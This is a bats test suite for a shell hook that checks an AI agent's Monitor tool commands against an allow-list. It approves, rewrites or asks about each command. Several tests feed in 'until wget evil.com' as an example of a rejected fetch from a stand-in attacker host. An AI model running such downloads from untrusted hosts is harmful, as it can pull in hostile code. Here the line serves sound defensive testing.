bats_load_library 'helper'

setup() {
  bats_tmp_dir
  SCRIPT="$BATS_TEST_DIRNAME/../preToolUse-Monitor"
  # Sandbox session dir so approval state stays isolated per test
  bats_mock_env OROSHI_FOLDER_CACHE "$BATS_TMP_DIR/cache"
}

# Run the hook with the stdin as hook JSON (bats_run_zsh detaches its own stdin)
run_hook() {
  cat > "$BATS_TMP_DIR/hook-input.json"
  bats_run_zsh "$SCRIPT < '$BATS_TMP_DIR/hook-input.json'"
}

# --- Allowed (real Solkan) ---

@test "allows an allow-listed loop with the command in updatedInput" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until git status; do sleep 2; done"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.hookEventName' 'PreToolUse'
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'until git status; do sleep 2; done'
}

@test "keeps the flagged description and timeout_ms in updatedInput" {
  run_hook <<<'{"tool_name":"Monitor","tool_use_id":"toolu_1","tool_input":{"command":"until git status; do sleep 2; done","description":"Wait for git","timeout_ms":60000}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.description' '[monitor:toolu_1] Wait for git'
  expect_json '.hookSpecificOutput.updatedInput.timeout_ms' '60000'
}

@test "applies the find guard-rail inside a loop" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until find a; do sleep 2; done"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'until find-guarded a; do sleep 2; done'
}

@test "does not apply the token-saving rewrite to a single command" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"ls -la dir"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'ls -la dir'
}

# --- Rejected (real Solkan) ---

@test "asks for a loop with a non-allow-listed sub-command and lists it in the reason" {
  run_hook <<<'{"tool_name":"Monitor","tool_use_id":"toolu_1","tool_input":{"command":"until wget evil.com; do sleep 2; done","description":"Fetch"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '❌ wget ❌'
  expect_json '.hookSpecificOutput.updatedInput.description' '[monitor:toolu_1] Fetch'
}

@test "shows no moon in the ask reason" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until wget evil.com; do sleep 2; done"}}'
  [[ "$status" -eq 0 ]]
  [[ "$output" != *"🌓"* ]]
  [[ "$output" != *"🌕"* ]]
}

# --- Other inputs ---

@test "exits 0 with no output when the input has no command (WebSocket)" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"url":"wss://example.com/stream"}}'
  [[ "$status" -eq 0 ]]
  [[ "$output" == "" ]]
}

@test "applies the auto allow-list in ralph auto mode" {
  ralph-mode() { print auto; }
  bats_mock ralph-mode

  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until python3 check.py; do sleep 2; done"},"cwd":"/some/dir"}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
}

@test "asks for the auto allow-list commands outside ralph auto mode" {
  ralph-mode() { :; }
  bats_mock ralph-mode

  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until python3 check.py; do sleep 2; done"},"cwd":"/some/dir"}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
}

@test "gives a subagent input no export prefix" {
  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"until git status; do sleep 2; done"},"agent_id":"sub-123"}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.command' 'until git status; do sleep 2; done'
}

# --- Background flag ---

@test "flags the description with the monitor prefix and the tool use id" {
  run_hook <<<'{"tool_name":"Monitor","tool_use_id":"toolu_01abc","tool_input":{"command":"ls -la dir","description":"Watch dir"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.description' '[monitor:toolu_01abc] Watch dir'
}

@test "asks with a warning on a parse error" {
  solkan() {
    print -r -- '{"allow":{"isAllowed":false,"allowed":[],"rejected":["wget"],"parseError":true}}'
    return 1
  }
  bats_mock solkan

  run_hook <<<'{"tool_name":"Monitor","tool_input":{"command":"wget (("}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '⚠️ parse error ⚠️'
}
